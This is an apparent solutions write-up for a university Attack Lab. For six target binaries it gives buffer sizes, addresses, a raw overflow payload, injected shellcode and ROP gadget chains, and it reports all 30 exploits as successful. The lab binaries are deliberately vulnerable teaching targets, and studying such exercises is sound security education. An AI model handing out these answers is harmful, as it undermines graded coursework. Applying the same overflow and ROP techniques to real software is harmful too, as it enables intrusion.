# Attack Lab Solutions - Complete Writeup

## Overview

This document contains solutions for all 6 targets in the Attack Lab, with 5 phases each (30 total exploits).

- **Phases 1-3**: Code injection attacks on `ctarget`
- **Phases 4-5**: Return-Oriented Programming (ROP) attacks on `rtarget`

### Running Exploits

**Run all exploits:**
```bash
chmod +x run_all_exploits.sh
./run_all_exploits.sh
```

**Run individual target:**
```bash
chmod +x target1/run_exploits.sh
./target1/run_exploits.sh
```

**Run single phase:**
```bash
cd target1
setarch $(uname -m) -R sh -c "cat phase1.txt | ./hex2raw | ./ctarget -q"
```

---

## Target 1

| Property | Value |
|----------|-------|
| Cookie | `0x59b997fa` |
| Buffer Size | 40 bytes (0x28) |
| Buffer Address | `0x5561dc88` |
| touch1 | `0x555555555b10` |
| touch2 | `0x555555555b3e` |
| touch3 | `0x555555555c19` |

### Phase 1 - Buffer Overflow to touch1
Overflow the buffer with 40 bytes of padding, then overwrite return address with touch1.

```
00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00
00 00 00 00 00 00 00 00
10 5b 55 55 55 55 00 00   /* touch1 */
```

### Phase 2 - Code Injection for touch2(cookie)
Inject shellcode that sets %rdi to cookie value and jumps to touch2.

```asm
movq   $0x59b997fa, %rdi    /* cookie value */
movabs $0x555555555b3e, %rax /* touch2 address */
pushq  %rax
ret
```

### Phase 3 - Code Injection for touch3(cookie_string)
Inject shellcode that sets %rdi to pointer of cookie string and jumps to touch3.

Cookie string: `"59b997fa"` (ASCII: `35 39 62 39 39 37 66 61 00`)

### Phase 4 - ROP Attack for touch2(cookie)
Gadget chain:
1. `popq %rax` @ 0x555555555cdf
2. Cookie value: 0x59b997fa
3. `movq %rax, %rdi` @ 0x555555555cb5
4. touch2 address

### Phase 5 - ROP Attack for touch3(cookie_string)
8-gadget chain using add_xy to compute string pointer:
1. `movq %rsp, %rax` - capture stack pointer
2. `movq %rax, %rdi` - save base address
3. `popq %rax` - load offset
4. `movl %eax, %edx` - transfer through registers
5. `movl %edx, %ecx`
6. `movl %ecx, %esi`
7. `add_xy` - compute rdi + rsi
8. `movq %rax, %rdi` - set argument
9. Jump to touch3

---

## Target 2

| Property | Value |
|----------|-------|
| Cookie | `0x47db4e3a` |
| Buffer Size | 56 bytes (0x38) |
| Buffer Address | `0x55652788` |
| touch1 | `0x555555555b68` |
| touch2 | `0x555555555b96` |
| touch3 | `0x555555555c71` |

### Key Gadgets
- `popq %rax` @ 0x555555555d1e
- `movq %rax, %rdi` @ 0x555555555d0d
- `movq %rsp, %rax` @ 0x555555555dd4
- `movl %eax, %ecx` @ 0x555555555d4e
- `movl %ecx, %edx` @ 0x555555555dbf
- `movl %edx, %esi` @ 0x555555555d69
- `add_xy` @ 0x555555555d41

Cookie string: `"47db4e3a"` (ASCII: `34 37 64 62 34 65 33 61 00`)

---

## Target 3

| Property | Value |
|----------|-------|
| Cookie | `0x754e7ddd` |
| Buffer Size | 24 bytes (0x18) |
| Buffer Address | `0x55645408` |
| touch1 | `0x555555555b1b` |
| touch2 | `0x555555555b49` |
| touch3 | `0x555555555c24` |

### Key Gadgets
- `popq %rax` @ 0x555555555ce6
- `movq %rax, %rdi` @ 0x555555555cc5
- `movq %rsp, %rax` @ 0x555555555d28
- `movl %eax, %ecx` @ 0x555555555dc7
- `movl %ecx, %edx` @ 0x555555555d13
- `movl %edx, %esi` @ 0x555555555d3d
- `add_xy` @ 0x555555555cf1

Cookie string: `"754e7ddd"` (ASCII: `37 35 34 65 37 64 64 64 00`)

---

## Target 4

| Property | Value |
|----------|-------|
| Cookie | `0x232add1b` |
| Buffer Size | 40 bytes (0x28) |
| Buffer Address | `0x5561f898` |
| touch1 | `0x555555555c6e` |
| touch2 | `0x555555555c9c` |
| touch3 | `0x555555555d77` |

### Key Gadgets
- `popq %rax` @ 0x555555555e27
- `movq %rax, %rdi` @ 0x555555555e14
- `movq %rsp, %rax` @ 0x555555555e5b
- `movl %eax, %edx` @ 0x555555555e84
- `movl %edx, %ecx` @ 0x555555555ea7
- `movl %ecx, %esi` @ 0x555555555ef3
- `add_xy` @ 0x555555555e46

Cookie string: `"232add1b"` (ASCII: `32 33 32 61 64 64 31 62 00`)

---

## Target 5

| Property | Value |
|----------|-------|
| Cookie | `0x11560ebd` |
| Buffer Size | 56 bytes (0x38) |
| Buffer Address | `0x5561e608` |
| touch1 | `0x555555555c36` |
| touch2 | `0x555555555c64` |
| touch3 | `0x555555555d3f` |

### Key Gadgets
- `popq %rax` @ 0x555555555df1
- `movq %rax, %rdi` @ 0x555555555ddb
- `movq %rsp, %rax` @ 0x555555555eb9
- `movl %eax, %edx` @ 0x555555555ea6
- `movl %edx, %ecx` @ 0x555555555e16
- `movl %ecx, %esi` @ 0x555555555e64
- `add_xy` @ 0x555555555e0f

Cookie string: `"11560ebd"` (ASCII: `31 31 35 36 30 65 62 64 00`)

---

## Target 6

| Property | Value |
|----------|-------|
| Cookie | `0x3e52dff5` |
| Buffer Size | 24 bytes (0x18) |
| Buffer Address | `0x55629f28` |
| touch1 | `0x555555555c87` |
| touch2 | `0x555555555cb5` |
| touch3 | `0x555555555d90` |

### Key Gadgets
- `popq %rax` @ 0x555555555e30
- `movq %rax, %rdi` @ 0x555555555e26
- `movq %rsp, %rax` @ 0x555555555e8d
- `movl %eax, %edx` @ 0x555555555e9b
- `movl %edx, %ecx` @ 0x555555555eec
- `movl %ecx, %esi` @ 0x555555555ed1
- `add_xy` @ 0x555555555e5f

Cookie string: `"3e52dff5"` (ASCII: `33 65 35 32 64 66 66 35 00`)

---

## Attack Techniques Summary

### Code Injection (Phases 1-3)
These attacks exploit the fact that `ctarget` has an executable stack. We:
1. Fill the buffer with our shellcode
2. Add padding to reach the return address
3. Overwrite the return address with the buffer address
4. When `getbuf` returns, it jumps to our shellcode

### Return-Oriented Programming (Phases 4-5)
`rtarget` has a non-executable stack, so we use existing code snippets ("gadgets") ending in `ret`:

**Phase 4 Chain:**
```
popq %rax          ; pop cookie into rax
<cookie value>     ; value to pop
movq %rax, %rdi    ; move to first argument
<touch2 address>   ; return to touch2
```

**Phase 5 Chain:**
```
movq %rsp, %rax    ; get stack pointer
movq %rax, %rdi    ; save base in rdi
popq %rax          ; pop offset
<offset value>     ; offset to string (0x48)
movl %eax, %edx    ; transfer through 32-bit regs
movl %edx, %ecx    ; (no direct movl %eax, %esi available)
movl %ecx, %esi    ; now offset is in esi
add_xy             ; rax = rdi + rsi = string pointer
movq %rax, %rdi    ; set argument
<touch3 address>   ; return to touch3
<cookie string>    ; ASCII representation of cookie
```

---

## Results Summary

| Target | Cookie | Buffer | P1 | P2 | P3 | P4 | P5 |
|--------|--------|--------|----|----|----|----|----| 
| 1 | 0x59b997fa | 40 | ✅ | ✅ | ✅ | ✅ | ✅ |
| 2 | 0x47db4e3a | 56 | ✅ | ✅ | ✅ | ✅ | ✅ |
| 3 | 0x754e7ddd | 24 | ✅ | ✅ | ✅ | ✅ | ✅ |
| 4 | 0x232add1b | 40 | ✅ | ✅ | ✅ | ✅ | ✅ |
| 5 | 0x11560ebd | 56 | ✅ | ✅ | ✅ | ✅ | ✅ |
| 6 | 0x3e52dff5 | 24 | ✅ | ✅ | ✅ | ✅ | ✅ |

**Total: 30/30 exploits successful**
